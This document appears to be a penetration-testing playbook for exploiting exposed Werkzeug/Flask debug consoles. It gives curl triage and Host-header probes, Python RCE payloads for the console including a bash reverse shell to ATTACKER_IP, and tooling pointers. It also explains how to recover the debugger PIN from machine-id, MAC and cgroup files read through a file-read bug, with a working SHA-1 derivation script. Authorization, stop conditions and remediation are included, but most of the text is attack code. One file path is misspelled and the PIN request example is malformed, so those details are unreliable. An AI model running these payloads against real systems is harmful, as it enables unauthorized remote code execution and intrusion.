# Werkzeug / Flask Debug Console — Field Playbook

## Scope, Preconditions, and Legal Gate

| Item | Requirement |
|---|---|
| Authorization | Written engagement scope naming the host; debug endpoints are in-scope only if explicitly listed |
| App state | Werkzeug debugger enabled (`app.run(debug=True)`, `FLASK_DEBUG=1`, or `flask run --debug`) |
| Console state | Either unlocked (`/console` executes) or locked behind the PIN |
| Host behavior | Modern Werkzeug (2.x/3.x) serves the debugger only for trusted Host values; unrelated Host → HTTP 400 |
| PIN path | Locked console **plus** an arbitrary file-read primitive on the same host |
| Network | App reachable directly, or through a tunnel/proxy that preserves the `Host` header |

Production warning to relay to the client in one line: the debugger must never be reachable in production; exposure is an incident, not just a finding.

---

## 1. Debugger Reachability Triage

**When to use:** First action against any Flask/Werkzeug target — establishes whether `/console` exists, is unlocked, or is host-gated, before attempting anything else.

1. Confirm the target is Werkzeug-backed and the debugger is on:

```bash
curl -sS -i http://TARGET/console
```

2. Check for a forced error page (any unhandled exception renders the debugger traceback + PIN prompt):

```bash
curl -sS -i "http://TARGET/nonexistent-path-$(date +%s)"
```

3. Inspect the response body for the PIN banner:

```
The console is locked and needs to be unlocked by entering the PIN.
You can find the PIN printed out on the standard output of your
shell that runs the server
```

4. Record status codes, `Server:` header, `X-Powered-By`, and the presence of `/console` markup in a notes table:

| Check | Result |
|---|---|
| `/console` HTTP status | |
| Forced-error page rendered | |
| Console locked or unlocked | |
| Server/Werkzeug version leaked | |
| Arbitrary file read available (Y/N) | |

---

## 2. Debugger Host Boundary Check

**When to use:** Whenever `/console` returns 400 or a redirect — to distinguish "not a Werkzeug debugger" from "debugger present but Host not trusted," and to avoid a false RCE claim.

1. Modern Werkzeug serves the debug console only for trusted hosts and returns **400 for an untrusted browser origin**. Default trusted set: local hostnames and `127.0.0.1`; `run_simple` also trusts its configured hostname.
2. Compare two requests: expected Host vs. an unrelated host routed to the same server.

```bash
curl -sS -o /dev/null -w '%{http_code}\n' -H 'Host: TARGET' http://TARGET/console
curl -sS -o /dev/null -w '%{http_code}\n' -H 'Host: unrelated-domain.example' http://TARGET/console
```

3. Enumerate candidate trusted Host values and record which return a non-400:

```bash
for h in TARGET localhost 127.0.0.1 0.0.0.0 app.local dev.local internal.local; do
  code=$(curl -sS -o /dev/null -w '%{http_code}' -H "Host: $h" http://TARGET/console)
  echo "$h $code"
done
```

4. Interpretation rules:
   - Any non-400 under a Host you did not expect → configuration and version review; **do not** claim execution from host behavior alone.
   - Historical DNS-rebinding path (older versions): attacker-controlled domain/subdomain reaching a localhost-bound debugger required **all** of: a developer interacting with the attacker origin, the developer entering the debugger PIN, and the attacker knowing a route that triggers an exception. Host behavior alone does not establish this path.
5. If the console still renders under a trusted Host, proceed to §3; if the console renders unlocked, proceed to §3 with no PIN work.

---

## 3. Console RCE (Unlocked Debugger)

**When to use:** The console at `/console` renders the Python REPL without demanding a PIN, or a valid PIN has been recovered.

1. Open the debugger console endpoint and confirm it accepts Python statements:

```
__import__('os').popen('whoami').read();
```

2. Read the execution user and host identity:

```python
__import__('os').popen('id; hostname; pwd').read();
```

3. Escalate to a shell if available (bind/reverse shell, per engagement rules — confirm out-of-scope egress first):

```python
__import__('os').popen('bash -i >& /dev/tcp/ATTACKER_IP/9001 0>&1').read();
```

4. Establish persistence-in-scope only if agreed in scope; otherwise collect proof: process listing, config files, application source.
5. Record the finding with the exact request, Host header used, and the console output.

**Automation alternatives:** public tooling `Werkzeug-Debug-RCE` and a Metasploit module exist.

```bash
python3 Werkzeug-Debug-RCE.py -u http://TARGET/console
msfconsole -q -x 'search werkzeug'
```

---

## 4. PIN Recovery — Reconnaissance

**When to use:** Console is locked and you have an arbitrary file-read primitive (LFI, SSRF to `file://`, backup file exposure, container mount, or a leaked source archive).

1. Identify the exact deployed Werkzeug version — the PIN algorithm has changed across releases, so study `debug/__init__.py` (older) or `security.py` (newer) **for the deployed version only**.

```bash
curl -sS http://TARGET/console | grep -iE 'werkzeug|version|traceback'
```

2. Read the PIN algorithm source and the app entry point through the file-read primitive:

```
/path/to/site-packages/werkzeug/debug/__init__.py
/path/to/site-packages/werkzeug/security.py
/path/to/app.py
```

3. Collect the two required input groups — `probably_public_bits` and `private_bits` — using the table in §5; each row names the exact file to read and how to compute it.
4. Read the server's stdout if reachable (container logs, systemd unit, process fd):

```bash
docker logs CONTAINER_ID 2>&1 | grep -i -A3 'PIN\|Debugger'
```

5. Do not brute-force the PIN: Werkzeug throttles and locks the console after failed attempts, and 400/403 responses after repeated tries are a strong signal to stop this path.

---

## 5. PIN Recovery — Input Matrix

**When to use:** Directly after §4 reconnaissance; one row per required bit.

| Bit | Value / meaning | How to obtain |
|---|---|---|
| `username` | User who initiated the Flask session | `whoami` / `id` output from the app container; session cookie owner |
| `modname` | Usually `flask.app` | Read `flask/app.py` |
| `getattr(app, '__name__', getattr(app.__class__, '__name__'))` | Typically `Flask` | Read app source; confirm the app object's name |
| `getattr(mod, '__file__', None)` | Full path to `app.py` in the Flask package, e.g. `/usr/local/lib/python3.5/dist-packages/flask/app.py` | Read the file path via file read; if `app.py` is absent, try `app.pyc` |
| `uuid.getnode()` (private bit) | MAC address as decimal | Active interface MAC, converted hex → decimal |
| `get_machine_id()` (private bit) | `/etc/machine-id` or `/proc/sys/kernel/rrandom/boot_id`, concatenated with the first line of `/proc/self/cgroup` after the last `/` | Read both files |
| `cookie_name` / salt values (newer versions) | Values the deployed algorithm mixes in | Read `werkzeug/security.py` for the deployed version |

MAC address collection:

```bash
ip -br link
cat /sys/class/net/ens3/address
cat /proc/net/arp
```

Hex → decimal conversion (example MAC `56:00:02:7a:23:ac`):

```
>>> print(0x5600027a23ac)
94558041547692
```

---

## 6. PIN Recovery — Reproduction and Console Entry

**When to use:** All bits in §5 are collected; the goal is the console PIN string to unlock `/console`.

1. Implement the algorithm **as found in the deployed version's source** (SHA-1 based in common releases: hash the public/private bits in order, then the version-specific salt/cookie-name inputs). Do not assume a historical variant.
2. Compute the PIN locally:

```python
import hashlib, itertools, uuid

probably_public_bits = [USERNAME, MODNAME, APP_NAME]
private_bits = [str(MAC_DECIMAL), MACHINE_ID]

h = hashlib.sha1()
for bit in itertools.chain(probably_public_bits, private_bits):
    if not bit:
        continue
    h.update(bit.encode("utf-8") if isinstance(bit, str) else bit)
h.update(b"cookiesalt")
h.update(COOKIE_NAME.encode("utf-8"))
h.update(b"pinsalt")
h.update(str(None).encode("utf-8"))
num = None
h.update(("|" + "pin-cookie" + "|").encode("utf-8"))
h.update(str(num).encode("utf-8"))
h.update(b"|")
print(h.hexdigest()[:8])
```

3. Adjust the salt/cookie-name/`num` arguments to match the deployed source exactly — mismatch yields a wrong PIN.
4. Submit the PIN in the debugger console:

```bash
curl -sS -i -X POST 'http://TARGET/console' \
  -H 'Host: TARGET' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'pin=XXXXXXXX&cmd=__import__("os").popen("whoami").read();&frm=0&s=XXXXXXXX'
```

5. If the PIN is rejected, re-derive one variable at a time (session username, app `__name__`, MAC vs. machine-id selection) rather than retrying blindly; too many failures locks the console.
6. On success, continue with §3.

---

## 7. Findings to Report

| Finding | Evidence to capture | Remediation |
|---|---|---|
| Debugger exposed on production | URL, status, Host used | Disable `debug` in production; remove Werkzeug from prod image |
| Unlocked debugger → RCE | Console output of `id`/`whoami` | Same as above; treat as RCE |
| Debugger reachable via trusted-Host misconfiguration | Host header → 200 | Restrict `TRUSTED_HOSTS`/bind to loopback, reverse-proxy deny `/console` |
| PIN derivable from low-privilege file read | Bit values + computed PIN | Don't rely on the PIN as a control; rotate image, remove source/deploy artifacts |
| Debug PIN printed to stdout and log-accessible | Log excerpt | Restrict log access; treat logs as secret material |
| Sensitive files reachable through the app's own LFI | Path + content excerpt | Fix the LFI; assess credential exposure separately |

---

## 8. Stop Conditions

- Console locked and no file-read primitive → do not brute-force the PIN; pivot to other assessment tracks.
- Repeated failed PIN attempts → stop this path (console lockout).
- Host boundary shows 400 for all candidates → debugger is host-gated; revisit only with a client-supplied trusted Host value in scope.
- Any host where the debugger is proven live: notify the engagement lead before proceeding to execution payloads, so it can be handled as a coordinated incident rather than an unannounced test action.
